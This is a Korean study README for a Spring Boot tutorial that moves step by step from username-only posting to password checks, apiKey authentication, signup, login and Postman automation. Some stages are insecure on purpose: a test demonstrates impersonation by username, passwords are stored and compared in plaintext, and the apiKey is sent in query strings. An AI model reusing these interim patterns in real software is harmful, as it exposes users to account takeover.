- [`GlobalExceptionHandler`](https://github.com/zoek1211/auth/blob/005/src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java) — `ConstraintViolationException` → `400-1`
  - msg 를 body 검증과 같은 `필드-제약조건-메시지` 형식으로 (`username-NotBlank-must not be blank`)
  - 강의는 messageTemplate 문자열을 잘라 제약조건 이름을 얻지만, 여기서는 `ConstraintDescriptor` 의 애너테이션 타입 이름을 사용
- [테스트](https://github.com/zoek1211/auth/blob/005/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java) — 기존 작성 테스트에 `?username=user1`, 신규 4개
  - username 에 따라 작성자 결정 / 누락 → 400 / 없는 username → 404 / **사칭 가능** 재현

**핵심 코드**

```java
@Validated // 메서드 "파라미터"에 붙인 @NotBlank 등을 동작시킨다.
public class ApiV1PostController {

    public RsData<PostDto> write(
            @RequestBody @Valid PostWriteReqBody reqBody,
            // 애너테이션 없는 단순 타입 파라미터 = @RequestParam(required = false) → 없으면 null
            // 그래서 @NotBlank 로 직접 막는다.
            @NotBlank String username
    ) {
        // 없는 username 이면 Optional.get() → NoSuchElementException → 404
        Member actor = memberService.findByUsername(username).get();
        // ...
    }
}
```

```java
// GlobalExceptionHandler — 파라미터 검증 실패 → 400-1
@ExceptionHandler(ConstraintViolationException.class)
public ResponseEntity<RsData<Void>> handle(ConstraintViolationException ex) {
    String msg = ex.getConstraintViolations()
            .stream()
            .map(violation -> {
                // propertyPath "write.username" → 마지막 노드 "username"
                String field = null;
                for (Path.Node node : violation.getPropertyPath()) field = node.getName();

                // 깨진 제약조건: @NotBlank → "NotBlank"
                String code = violation.getConstraintDescriptor()
                        .getAnnotation().annotationType().getSimpleName();

                return field + "-" + code + "-" + violation.getMessage();
            })
            .sorted()
            .collect(Collectors.joining("\n"));

    return new ResponseEntity<>(new RsData<>("400-1", msg), BAD_REQUEST);
}
```

**코드 읽기 — 검증 두 종류**

| | body 검증 | 파라미터 검증 |
|---|---|---|
| 붙이는 곳 | `@RequestBody @Valid PostWriteReqBody` 안의 필드 | 메서드 파라미터에 직접 (`@NotBlank String username`) |
| 동작 조건 | `@Valid` 만 있으면 됨 | 클래스에 **`@Validated`** 필요 (AOP 로 동작) |
| 실패 시 예외 | `MethodArgumentNotValidException` | `ConstraintViolationException` |
| 응답 | `400-1` `title-NotBlank-...` | `400-1` `username-NotBlank-...` |

예외 종류는 달라도 **클라이언트가 받는 모양은 같게** 맞췄습니다. 클라이언트는 어디서 검증됐는지 몰라도 됩니다.

> **남은 문제: 사칭이 가능하다.** user2 가 `?username=user1` 로 보내면 user1 의 글이 됩니다.
> username 은 공개 정보라 누구나 알 수 있습니다.

**확인**: `./gradlew test` — 21개 통과

## 006 · password 로 사칭 방지

> 변경분: [`005...006`](https://github.com/zoek1211/auth/compare/005...006) · 강의 10강

username 은 누구나 알 수 있지만 **password 는 본인만 압니다.** 둘 다 받아서 사칭을 막습니다.

```http
POST /api/v1/posts?username=user1&password=1234
```

**바꾼 점**
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/006/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java)
  - `@NotBlank @Size(min = 2, max = 30) String password` 추가 (username 에도 같은 `@Size` — 강사 코드와 맞춤)
  - 비밀번호 불일치 → `IllegalArgumentException("비밀번호가 일치하지 않습니다.")`
- [테스트](https://github.com/zoek1211/auth/blob/006/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)
  - 모든 작성 요청에 `&password=1234`
  - "사칭 가능" 테스트 → **"비밀번호가 틀리면 작성되지 않는다"** 로 교체

**핵심 코드**

```java
public RsData<PostDto> write(
        @RequestBody @Valid PostWriteReqBody reqBody,
        @NotBlank @Size(min = 2, max = 30) String username,
        @NotBlank @Size(min = 2, max = 30) String password // 본인만 아는 값 → 사칭 방지
) {
    Member actor = memberService.findByUsername(username).get(); // 없으면 404

    // GlobalExceptionHandler 가 처리하지 않는 예외 → 클라이언트는 500 을 받는다. (다음 단계에서 통일)
    if (!actor.getPassword().equals(password))
        throw new IllegalArgumentException("비밀번호가 일치하지 않습니다.");
    // ...
}
```

**코드 읽기**
- 비교는 `==` 가 아니라 `equals` 입니다. 문자열 `==` 는 내용이 아니라 같은 객체인지 비교합니다.
- 실패 두 가지가 **완전히 다른 모양**으로 나갑니다. 아래 표가 다음 단계의 동기입니다.

| 상황 | HTTP | 응답 |
|---|---|---|
| 없는 username | 404 | `{"resultCode":"404-1","msg":"해당 데이터가 존재하지 않습니다.",...}` |
| 비밀번호 틀림 | 500 | 스프링 기본 오류 JSON (RsData 아님) |

> **남은 문제**
> - 오류 양식이 통일되지 않는다: 없는 회원 → `404` + RsData, 비밀번호 틀림 → 처리되지 않은 예외(500)
> - 매 요청마다 username/password 를 보내야 한다
> - 클라이언트(앱/브라우저)에 username/password 를 저장해 둬야 한다

**확인**: `./gradlew test` — 21개 통과

## 007 · ServiceException 으로 오류 응답 통일

> 변경분: [`006...007`](https://github.com/zoek1211/auth/compare/006...007) · 강의 11~12강

인증 실패 응답을 **하나의 양식**으로 통일합니다. 기본 예외는 메시지 하나만 담을 수 있으니,
**resultCode + msg** 를 함께 담는 `ServiceException` 을 만듭니다.

| 상황 | 006 (이전) | 007 (이후) |
|---|---|---|
| 없는 회원 | `404` / `404-1` "해당 데이터가 존재하지 않습니다." | `401` / `401-1` "존재하지 않는 회원입니다." |
| 비밀번호 틀림 | `500` (처리되지 않은 예외) | `401` / `401-2` "비밀번호가 일치하지 않습니다." |

**바꾼 점**
- [`ServiceException`](https://github.com/zoek1211/auth/blob/007/src/main/java/com/back/global/exception/ServiceException.java) — `resultCode`, `msg`, `getRsData()`
- [`GlobalExceptionHandler`](https://github.com/zoek1211/auth/blob/007/src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java)
  - `ServiceException` 처리기: `HttpServletResponse` 로 상태코드를 **직접** 설정
    (예외 처리기는 컨트롤러가 아니라서 [`ResponseAspect`](https://github.com/zoek1211/auth/blob/007/src/main/java/com/back/global/aspect/ResponseAspect.java) 가 동작하지 않음)
  - `@ControllerAdvice` → `@RestControllerAdvice` (RsData 를 그대로 반환해도 JSON 응답)
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/007/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java) — `.get()` / `IllegalArgumentException` → `ServiceException("401-1" / "401-2")`
- [테스트](https://github.com/zoek1211/auth/blob/007/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java) — 두 실패 케이스 모두 HTTP 401 + RsData 검증

**핵심 코드**

```java
// global/exception/ServiceException.java
// "클라이언트에게 그대로 보여줘도 되는" 실패. resultCode 로 HTTP 상태코드까지 정한다.
public class ServiceException extends RuntimeException { // unchecked → throws 선언 불필요, @Transactional 롤백 대상
    private final String resultCode;
    private final String msg;

    public ServiceException(String resultCode, String msg) {
        super(resultCode + " : " + msg); // 로그에서도 어떤 실패인지 바로 보이게
        this.resultCode = resultCode;
        this.msg = msg;
    }

    public RsData<Void> getRsData() {
        return new RsData<>(resultCode, msg); // 실패 응답이라 data 없음
    }
}
```

```java
// GlobalExceptionHandler
@ExceptionHandler(ServiceException.class)
public RsData<Void> handle(ServiceException ex, HttpServletResponse response) {
    RsData<Void> rsData = ex.getRsData();

    // 여기는 컨트롤러가 아니라 ResponseAspect 가 동작하지 않는다 → 상태코드를 직접 설정
    response.setStatus(rsData.statusCode()); // "401-2" → 401

    return rsData;
}
```

```java
// ApiV1PostController.write (007 시점)
Member actor = memberService.findByUsername(username)
        .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 회원입니다."));

if (!actor.getPassword().equals(password))
    throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");
```

**코드 읽기**
- **401 vs 404**: "없는 회원"은 데이터를 못 찾은 게 아니라 **"당신이 누구인지 확인하지 못했다"(인증 실패)** 입니다. 그래서 401.
- `Optional.get()` → `orElseThrow(...)`: 비었을 때 어떤 예외를 던질지 **내가 정합니다.**
- 이제 컨트롤러는 "실패하면 `ServiceException` 을 던진다"만 알면 됩니다. 응답 모양은 예외 처리기가 책임집니다.

> **남은 문제**
> - 매 요청마다 username/password 를 보내야 한다 (개인정보가 매번 네트워크를 탄다)
> - 클라이언트에 username/password 를 저장해 둬야 한다

**확인**: `./gradlew test` — 21개 통과

## 008 · apiKey 인증

> 변경분: [`007...008`](https://github.com/zoek1211/auth/compare/007...008) · 강의 14~15강 (13·16·17강)

username/password 대신 **apiKey** 를 신분증으로 씁니다. (13강 총정리)
- 매 요청마다 개인정보(username/password)가 네트워크를 타는 것은 위험합니다.
- 클라이언트가 username/password 를 저장하는 것도 위험합니다.
- apiKey 가 유출되는 것도 문제지만, 비밀번호가 유출되는 것보다는 피해가 작습니다. 탈취가 더 어려워지는 것은 아닙니다. (16강)

```http
POST /api/v1/posts?apiKey=3f2b8c1e-...
Content-Type: application/json

{ "title": "제목", "content": "내용" }
```

| 상황 | HTTP | resultCode | msg |
|---|---|---|---|
| 성공 | 201 | `201-1` | `{id}번 글이 작성되었습니다.` |
| apiKey 누락 | 400 | `400-1` | `apiKey-NotBlank-must not be blank` |
| apiKey 형식 오류 (30~50자 아님) | 400 | `400-1` | `apiKey-Size-size must be between 30 and 50` |
| 존재하지 않는 apiKey | 401 | `401-1` | `존재하지 않는 apiKey 입니다.` |

**바꾼 점**
- [`Member`](https://github.com/zoek1211/auth/blob/008/src/main/java/com/back/domain/member/member/entity/Member.java)
  - `apiKey` 추가: `@Column(unique = true)`, 생성 시 `UUID.randomUUID()` 발급
  - `username` 에 `@Column(unique = true)` 추가 (14강)
- [`MemberRepository`](https://github.com/zoek1211/auth/blob/008/src/main/java/com/back/domain/member/member/repository/MemberRepository.java), [`MemberService`](https://github.com/zoek1211/auth/blob/008/src/main/java/com/back/domain/member/member/service/MemberService.java) — `findByApiKey` 추가
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/008/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java)
  - `username`, `password` 파라미터 제거 → `@NotBlank @Size(min = 30, max = 50) String apiKey`
  - 없는 apiKey → `ServiceException("401-1", "존재하지 않는 apiKey 입니다.")`
- 테스트
  - [글 작성 테스트](https://github.com/zoek1211/auth/blob/008/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java): 성공, apiKey 누락 400, 짧은 apiKey 400, 없는 apiKey 401(글이 생성되지 않음까지 확인), username/password 로는 인증되지 않음
  - [`MemberServiceTest`](https://github.com/zoek1211/auth/blob/008/src/test/java/com/back/domain/member/member/service/MemberServiceTest.java): UUID 형식 apiKey 발급, 회원마다 다른 apiKey, `findByApiKey`

**핵심 코드 ① 발급** — 회원이 만들어질 때 apiKey 가 생깁니다.

```java
// domain/member/member/entity/Member.java
@Column(unique = true)          // 같은 username 이 둘이면 누구인지 특정할 수 없다.
private String username;

@Column(unique = true)          // apiKey 하나로 회원 한 명을 특정해야 한다. (unique 는 인덱스도 만든다 → 조회도 빠름)
private String apiKey;

public Member(String username, String password, String nickname) {
    this.username = username;
    this.password = password;
    this.nickname = nickname;
    this.apiKey = UUID.randomUUID().toString(); // 36자 랜덤 문자열. 추측이 사실상 불가능하다.
}
```

**핵심 코드 ② 조회**

```java
// MemberRepository: SELECT * FROM member WHERE api_key = ?
Optional<Member> findByApiKey(String apiKey);
```

**핵심 코드 ③ 인증** — 최종 [`ApiV1PostController.write`](src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java)

```java
@PostMapping
@Transactional
public RsData<PostDto> write(
        @RequestBody @Valid PostWriteReqBody reqBody,
        // UUID 는 36자. 말도 안 되는 값은 DB 조회 전에 @Size 로 걸러낸다.
        @NotBlank @Size(min = 30, max = 50) String apiKey
) {
    // 키의 주인 = 요청자. password 비교 단계가 따로 필요 없다.
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));

    Post post = postService.write(actor, reqBody.title, reqBody.content);

    return new RsData<>("201-1", "%d번 글이 작성되었습니다.".formatted(post.getId()), new PostDto(post));
}
```

**핵심 코드 ④ 테스트** — 회원의 실제 apiKey 를 꺼내서 요청합니다.

```java
// ApiV1PostControllerTest
private String apiKeyOf(String username) {
    return memberService.findByUsername(username).get().getApiKey(); // apiKey 는 랜덤이라 하드코딩할 수 없다.
}

@Test
@DisplayName("글 작성, 존재하지 않는 apiKey → 401-1")
void t13() throws Exception {
    long before = postService.count();

    mvc.perform(post("/api/v1/posts")
                    .param("apiKey", "00000000-0000-0000-0000-000000000000")
                    .contentType(MediaType.APPLICATION_JSON)
                    .content("""
                            { "title": "제목", "content": "내용" }
                            """))
            .andExpect(status().isUnauthorized())
            .andExpect(jsonPath("$.resultCode").value("401-1"));

    assertThat(postService.count()).isEqualTo(before); // 실패한 요청은 아무것도 남기지 않는다.
}
```

> 위 테스트 코드는 흐름을 보여주려고 줄인 것입니다. 실제 코드는 [테스트 파일](src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)을 보세요.

**코드 읽기**
- **username+password → apiKey 로 바뀐 것**: "아이디와 비밀번호를 대조"하던 일이 "키 하나로 조회"로 바뀌었습니다. 키 자체가 추측 불가능하고 unique 하기 때문에 가능합니다.
- **`@Size(min = 30, max = 50)`**: 형식이 말도 안 되는 값은 DB 를 건드리기 전에 400 으로 끝냅니다. 30~50 은 UUID(36자)에 여유를 둔 범위입니다.
- **400 과 401 의 경계**: 형식이 틀리면 400(요청이 잘못됨), 형식은 맞는데 주인이 없으면 401(누구인지 모름).
- **username unique**: 같은 username 이 둘이면 `findByUsername` 이 결과 두 개로 깨집니다. DB 가 막아주는 게 가장 확실합니다.

**실행 화면 (008 시점, Swagger UI)** — 이때는 apiKey 를 쿼리스트링으로 받아서 Swagger 의 파라미터 입력칸으로 보낼 수 있었습니다.
apiKey 는 [H2 콘솔](#5-참고-h2-콘솔에서-apikey-직접-보기)에서 직접 확인했습니다. (016 이후로는 헤더라서 Swagger 로 보낼 수 없음)

![Swagger UI (008): apiKey 쿼리 파라미터와 요청 본문](docs/images/swagger-write-request.png)

성공 201 — apiKey 의 주인(user1)이 작성자:

![Swagger UI (008): 201 응답](docs/images/swagger-write-201.png)

없는 apiKey → 401:

![Swagger UI (008): 401 응답](docs/images/swagger-write-401.png)

> **남은 문제 (17강)**: apiKey 는 username/password 와 달리 사람이 외워서 쓰기 어렵습니다.
> 후속 강의에서 username/password 로 **로그인**하면 apiKey 를 받는 구조로 개선합니다.

**확인**
- `./gradlew test` — 25개 통과
- 실제 서버(`bootRun`) + Swagger UI / curl 로 201·400·401 응답 확인

## 009 · 정리: 강의 코드와 다른 점

> 변경분: [`008...009`](https://github.com/zoek1211/auth/compare/008...009)

강사 저장소 [`015`](https://github.com/jhs512/p-14181-2/tree/015) 와 이 저장소 [`008`](https://github.com/zoek1211/auth/tree/008) 을 주석을 빼고 비교했습니다.
**운영 코드의 이름·패키지·API 계약·resultCode·DTO 필드는 같습니다.** 그래서 18강 이후 강의를 그대로 따라갈 수 있습니다.

| 구분 | 강사 코드 (`015`) | 이 저장소 (`008`) |
|---|---|---|
| 커밋 단위 | 강의 번호마다 (`002`~`015`, 14개) | 의미 단위 (`002`~`008`, 7개) + 문서 커밋 |
| `ConstraintViolationException` 처리 | `propertyPath` 를 `.` 으로 자르고 `messageTemplate` 을 파싱해 제약조건 이름을 얻음 | `propertyPath` 의 마지막 노드, `ConstraintDescriptor` 의 애너테이션 타입 이름 사용 ([코드](https://github.com/zoek1211/auth/blob/009/src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java)) — 결과 문자열은 같음 |
| `ServiceException.getRsData()` | `new RsData<>(resultCode, msg, null)` | `new RsData<>(resultCode, msg)` (같은 동작) |
| `BaseInitData` | 빈 `work3()` 미리 선언 | 선언하지 않음 (필요할 때 추가) |
| 실패 케이스 테스트 | 글 작성 성공만 apiKey 로 검증 | 누락 400 · 형식 오류 400 · 없는 apiKey 401(글 미생성) · username/password 로는 인증 안 됨 ([코드](https://github.com/zoek1211/auth/blob/009/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)) |
| 회원 테스트 | 없음 | [`MemberServiceTest`](https://github.com/zoek1211/auth/blob/009/src/test/java/com/back/domain/member/member/service/MemberServiceTest.java) — 샘플 회원, UUID apiKey 발급, 회원별로 다른 apiKey, `findByApiKey` |
| 진화 단계 테스트 | - | 각 단계의 "남은 문제"를 테스트로 재현 (005 사칭 가능, 006 처리되지 않는 예외) |
| 주석 | 거의 없음 | 강의 번호와 이유를 담은 공부용 주석 |
| Spring Boot / description | 4.2.0 / `p-14181-2` | 4.2.0 / `auth` |

**범위 밖 (후속 강의)**: 회원가입·로그인(18강~), 댓글 작성 인증(지금도 user1 고정), 글/댓글 수정·삭제 인가, 비밀번호 암호화, 쿠키·JWT·Spring Security

## 012 · 회원가입 API

> 변경분: [`011...012`](https://github.com/zoek1211/auth/compare/011...012) · 강의 18강

17강의 남은 문제는 **"apiKey 는 사람이 외울 수 없다"** 였습니다.
해결책은 "사람이 기억하는 username/password 로 **로그인**하면 apiKey 를 돌려받는 것"이고,
로그인하려면 먼저 스스로 **가입**할 수 있어야 합니다.

```http
POST /api/v1/members
Content-Type: application/json

{ "username": "usernew", "password": "1234", "nickname": "무명" }
```

| 상황 | HTTP | resultCode | msg |
|---|---|---|---|
| 성공 | 201 | `201-1` | `무명님 환영합니다. 회원가입이 완료되었습니다.` |
| 이미 있는 username | 409 | `409-1` | `이미 존재하는 아이디입니다.` |
| 필수값 누락/길이 오류 | 400 | `400-1` | `password-NotBlank-...` |

**바꾼 점**
- [`ApiV1MemberController`](https://github.com/zoek1211/auth/blob/012/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) (신규) — `POST /api/v1/members`, `MemberJoinReqBody`
- [`MemberDto`](https://github.com/zoek1211/auth/blob/012/src/main/java/com/back/domain/member/member/dto/MemberDto.java) (신규) — `id`, `createDate`, `modifyDate`, `name`
- [`ApiV1MemberControllerTest`](https://github.com/zoek1211/auth/blob/012/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java) (신규) — 성공 / 409 / 400

**핵심 코드**

```java
// ApiV1MemberController.join (012 시점)
public RsData<MemberDto> join(@RequestBody @Valid MemberJoinReqBody reqBody) {
    // 같은 username 이 있으면 409. (DB unique 제약도 있지만 그때는 500 이 나므로 미리 확인)
    memberService.findByUsername(reqBody.username())
            .ifPresent(_ -> { // `_` : 값은 안 쓰고 "있다"는 사실만 필요 (Java 22+)
                throw new ServiceException("409-1", "이미 존재하는 아이디입니다.");
            });

    Member member = memberService.join(reqBody.username(), reqBody.password(), reqBody.nickname());

    return new RsData<>(
            "201-1",
            "%s님 환영합니다. 회원가입이 완료되었습니다.".formatted(member.getName()),
            new MemberDto(member) // 가입 응답에도 apiKey 는 없다. 받으려면 로그인 (20강)
    );
}
```

```java
// MemberDto — 응답에 내보낼 회원 정보
public record MemberDto(int id, LocalDateTime createDate, LocalDateTime modifyDate, String name) {
    public MemberDto(Member member) {
        this(member.getId(), member.getCreateDate(), member.getModifyDate(), member.getName());
    }
}
```

**실행 화면 (Swagger UI)** — 가입 성공 201, 같은 username 으로 다시 가입하면 409

![Swagger UI: 회원가입 201](docs/images/swagger-join-201.png)

![Swagger UI: 회원가입 409](docs/images/swagger-join-409.png)

**코드 읽기**
- **409 Conflict**: 요청 형식은 맞지만(400 아님) **서버에 이미 있는 데이터와 충돌**합니다.
- **DB unique 가 있는데 왜 또 확인하나?** 제약 위반은 `DataIntegrityViolationException` → 처리기가 없어 500 이 됩니다.
  미리 조회해서 의미 있는 resultCode 로 답합니다. (동시에 같은 아이디로 가입하는 극단적인 경우는 DB 제약이 최후의 방어선)
- **MemberDto 에 없는 것**: `username`(로그인 아이디), `password`, `apiKey`(신분증 그 자체). 테스트에서 `doesNotExist()` 로 고정했습니다.
- **`ifPresent(_ -> { throw ... })`**: 람다 안에서 던진 `ServiceException` 은 unchecked 라 그대로 밖으로 전파됩니다.

> **남은 문제 (19강)**: "아이디 중복 금지"는 **가입이라는 비즈니스 규칙**인데 컨트롤러에 있습니다.
> 다른 경로(초기 데이터, 관리자 기능 등)로 가입하면 이 규칙을 건너뜁니다.

**확인**: `./gradlew test` — 28개 통과

## 013 · 중복 체크를 서비스로 (리팩토링)

> 변경분: [`012...013`](https://github.com/zoek1211/auth/compare/012...013) · 강의 19강

**동작은 그대로, 규칙의 위치만** 옮깁니다. API 응답(409-1)은 012 와 같습니다.

**바꾼 점**
- [`MemberService.join`](https://github.com/zoek1211/auth/blob/013/src/main/java/com/back/domain/member/member/service/MemberService.java) — 중복이면 `ServiceException("409-1", ...)`
- [`ApiV1MemberController.join`](https://github.com/zoek1211/auth/blob/013/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) — 중복 체크 제거, 서비스 호출만
- [`MemberServiceTest.t7`](https://github.com/zoek1211/auth/blob/013/src/test/java/com/back/domain/member/member/service/MemberServiceTest.java) (강의에 없음) — 컨트롤러 없이 서비스만 호출해도 409-1

**핵심 코드**

```java
// MemberService.join (013)
public Member join(String username, String password, String nickname) {
    // "같은 아이디로는 가입할 수 없다" = 가입의 비즈니스 규칙 → 서비스에 둔다.
    findByUsername(username)
            .ifPresent(_ -> {
                throw new ServiceException("409-1", "이미 존재하는 아이디입니다.");
            });

    Member member = new Member(username, password, nickname);

    return memberRepository.save(member);
}
```

```java
// ApiV1MemberController.join (013) — 컨트롤러는 요청을 받고 응답을 만드는 일만
Member member = memberService.join(reqBody.username(), reqBody.password(), reqBody.nickname());
```

**코드 읽기**
- **컨트롤러 vs 서비스**: 컨트롤러는 HTTP(요청 파싱, 검증, 응답 모양)를, 서비스는 **규칙**을 책임집니다.
  규칙이 컨트롤러에 있으면 [`BaseInitData`](src/main/java/com/back/global/initData/BaseInitData.java) 처럼 서비스를 직접 부르는 곳은 규칙을 건너뜁니다.
- **서비스가 HTTP 를 몰라도 되나?** `ServiceException` 은 resultCode/msg 만 들고 있고, 이를 HTTP 응답으로 바꾸는 건
  `GlobalExceptionHandler` 입니다. 서비스는 "실패했다, 이유는 이것"만 알립니다.
- **리팩토링 검증**: 012 의 컨트롤러 테스트(409)가 **수정 없이** 통과 → 동작이 바뀌지 않았다는 증거.
  서비스 단위 테스트는 "규칙이 서비스에 있다"는 것을 고정합니다.

**확인**: `./gradlew test` — 29개 통과 (012 테스트 무수정 통과 + 서비스 테스트 1개)

## 014 · 로그인 API — apiKey 발급

> 변경분: [`013...014`](https://github.com/zoek1211/auth/compare/013...014) · 강의 20강

4강에서 정의한 **로그인 = 신분증을 발급받는 행위**를 드디어 구현합니다.
username/password 가 맞으면 신분증(apiKey)을 돌려줍니다. 이제 apiKey 를 DB 에서 직접 꺼낼 필요가 없습니다.

```http
POST /api/v1/members/login
Content-Type: application/json

{ "username": "user1", "password": "1234" }
```

```json
{
  "resultCode": "200-1",
  "msg": "유저1님 환영합니다.",
  "data": {
    "item": { "id": 3, "createDate": "...", "modifyDate": "...", "name": "유저1" },
    "apiKey": "c3819370-c0ec-4381-ab85-23a71670cb82"
  }
}
```

| 상황 | HTTP | resultCode | msg |
|---|---|---|---|
| 성공 | 200 | `200-1` | `유저1님 환영합니다.` |
| 없는 username | 401 | `401-1` | `존재하지 않는 아이디입니다.` |
| 비밀번호 불일치 | 401 | `401-2` | `비밀번호가 일치하지 않습니다.` |

**바꾼 점**
- [`ApiV1MemberController.login`](https://github.com/zoek1211/auth/blob/014/src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java) — `MemberLoginReqBody`, `MemberLoginResBody(item, apiKey)`
- [`ApiV1MemberControllerTest`](https://github.com/zoek1211/auth/blob/014/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java) — 성공 / 401-1 / 401-2 / **가입 → 로그인 → 받은 apiKey 로 글 작성** 전체 흐름

**핵심 코드**

```java
// 로그인 응답 data: 누구인지(item) + 신분증(apiKey)을 나눠서 준다.
public record MemberLoginResBody(
        MemberDto item,
        String apiKey
) {
}

@PostMapping("/login")
@Transactional(readOnly = true) // 조회만 한다. apiKey 는 가입 때 이미 발급됨
public RsData<MemberLoginResBody> login(@RequestBody @Valid MemberLoginReqBody reqBody) {
    Member member = memberService.findByUsername(reqBody.username())
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 아이디입니다."));

    if (!member.getPassword().equals(reqBody.password()))
        throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");

    return new RsData<>(
            "200-1", // 새로 만든 데이터가 없으니 201 이 아니라 200
            "%s님 환영합니다.".formatted(member.getName()),
            new MemberLoginResBody(new MemberDto(member), member.getApiKey())
    );
}
```

```java
// 테스트: 클라이언트가 하는 일을 그대로 — 로그인 응답에서 apiKey 를 꺼내 다음 요청에 쓴다.
String loginResBody = mvc.perform(post("/api/v1/members/login")...)
        .andReturn().getResponse().getContentAsString();

String apiKey = JsonPath.read(loginResBody, "$.data.apiKey");

mvc.perform(post("/api/v1/posts").param("apiKey", apiKey)...)
        .andExpect(jsonPath("$.data.authorName").value("무명")); // 방금 가입한 회원이 작성자
```

**실행 화면 (Swagger UI)** — 로그인 200, `data.item` 은 공개 정보, `data.apiKey` 는 신분증

![Swagger UI: 로그인 200](docs/images/swagger-login-200.png)

**코드 읽기**
- **006~007 단계와 비교**: 그때는 **글을 쓸 때마다** username/password 를 보냈습니다. 이제는 **로그인할 때 한 번만** 보내고,
  이후엔 apiKey 만 보냅니다. 비밀번호 비교 코드는 같지만 위치가 "모든 요청"에서 "로그인 한 곳"으로 줄었습니다.
- **apiKey 를 MemberDto 에 넣지 않은 이유**: MemberDto 는 글 작성자 표시 등 **남에게 보여주는** 곳에도 쓰입니다.
  거기에 apiKey 가 있으면 남의 신분증이 새어 나갑니다. 신분증은 **본인 로그인 응답에만** 따로 담습니다.
- **로그인 실패 응답에 data 가 없음**: 테스트에서 `$.data` 가 없음을 확인 — 실패 시 절대 apiKey 를 주지 않습니다.
- **`@Transactional(readOnly = true)`**: 조회 전용이라는 의도 표시 + JPA 변경 감지(dirty checking) 생략으로 약간의 성능 이득.

> **남은 문제 (21강)**: 로그인 응답의 apiKey 를 Postman 의 **모든 요청에 손으로 복사**해 넣어야 합니다.

**확인**: `./gradlew test` — 33개 통과

## 015 · Postman 콜렉션 변수 apiKey 자동 갱신

> 변경분: [`014...015`](https://github.com/zoek1211/auth/compare/014...015) · 강의 21~22강

21·22강은 Postman 설정 강의라 서버 코드는 바뀌지 않습니다.
이 저장소에서는 설정을 **컬렉션 파일로 커밋**해서 누구나 Import 해서 같은 환경을 재현할 수 있게 했습니다.

| 강의 | 문제 | 해결 |
|---|---|---|
| 21강 | 요청마다 apiKey 를 손으로 붙여 넣는다 | 콜렉션 변수 `apiKey` 를 만들고 모든 요청에서 `?apiKey={{apiKey}}` 로 참조 |
| 22강 | 다른 회원으로 바꾸려면 로그인 응답의 apiKey 를 변수에 손으로 복사 | 로그인 요청의 **Post-response 스크립트**가 성공 시 자동으로 변수 갱신 |

**바꾼 점**
- [`postman/auth.postman_collection.json`](https://github.com/zoek1211/auth/blob/015/postman/auth.postman_collection.json) (신규)
  - 콜렉션 변수 `baseURL`, `apiKey`
  - `회원/회원가입` (실행마다 다른 username), `회원/로그인` (+ apiKey 저장 스크립트)
  - `글/다건 조회`, `글/작성` (`?apiKey={{apiKey}}`), `글/작성 - 없는 apiKey`
  - 요청마다 Tests(상태코드, resultCode, 작성자) 포함

**핵심 코드** — `로그인` 요청의 Post-response 스크립트 (22강)

```js
// ✅ 200(OK)이 아니면 바로 종료 — 실패한 로그인이 기존 apiKey 를 지우지 않게
if (pm.response.code !== 200) {
  console.log(`응답 코드가 200이 아님: ${pm.response.code}`);
  return;
}

// ✅ 200일 때만 apiKey 추출 (?. : 중간 값이 없어도 에러 대신 undefined)
const apiKey = pm.response.json()?.data?.apiKey;

if (!apiKey) {
  console.warn("apiKey가 응답에 없습니다.");
  return;
}

// ✅ 콜렉션 변수 저장 → 이후 모든 요청의 {{apiKey}} 가 이 값으로 바뀐다.
pm.collectionVariables.set("apiKey", apiKey);
console.log(`apiKey 교체 : ${apiKey}`);
```

**사용법**
1. Postman → **Import** → `postman/auth.postman_collection.json`
2. `회원/로그인` 실행 → 콘솔에 `apiKey 교체 : ...` → 컬렉션 **Variables** 탭에서 `apiKey` 값 확인
3. `글/작성` 실행 → 작성자 = 로그인한 회원. 로그인 body 를 `user2` 로 바꿔 다시 로그인하면 이후 글은 `유저2` 가 작성

**Postman CLI 로 전체 실행** (`./gradlew bootRun` 상태에서) — 로그인 → apiKey 자동 저장 → 그 키로 글 작성까지 한 번에 확인됩니다.

```bash
postman collection run postman/auth.postman_collection.json
```

![Postman CLI 컬렉션 실행: 로그인 후 apiKey 교체, 쿼리스트링 apiKey 로 글 작성](docs/images/postman-cli-run-query.png)

**코드 읽기**
- **콜렉션 변수 vs 환경 변수**: 콜렉션 변수는 그 컬렉션 안에서만 쓰이고 파일에 같이 저장됩니다.
  환경 변수는 local/dev/prod 처럼 **서버를 바꿀 때** 씁니다. 여기서 `apiKey` 는 "이 컬렉션의 현재 로그인 상태"라 콜렉션 변수가 맞습니다.
- **early return**: 로그인 실패(401) 응답에는 `data` 가 없습니다. 확인 없이 저장하면 `apiKey` 가 `undefined` 로 덮여
  이후 요청이 전부 400 이 됩니다.
- **서버 입장에서는 아무것도 바뀌지 않았다**: 서버는 여전히 기억력이 없고, 매 요청의 apiKey 만 봅니다.
  "로그인 상태 유지"는 전적으로 **클라이언트(Postman)가 apiKey 를 저장해 두는 것**입니다. 브라우저라면 이 역할을 쿠키가 합니다(2부).

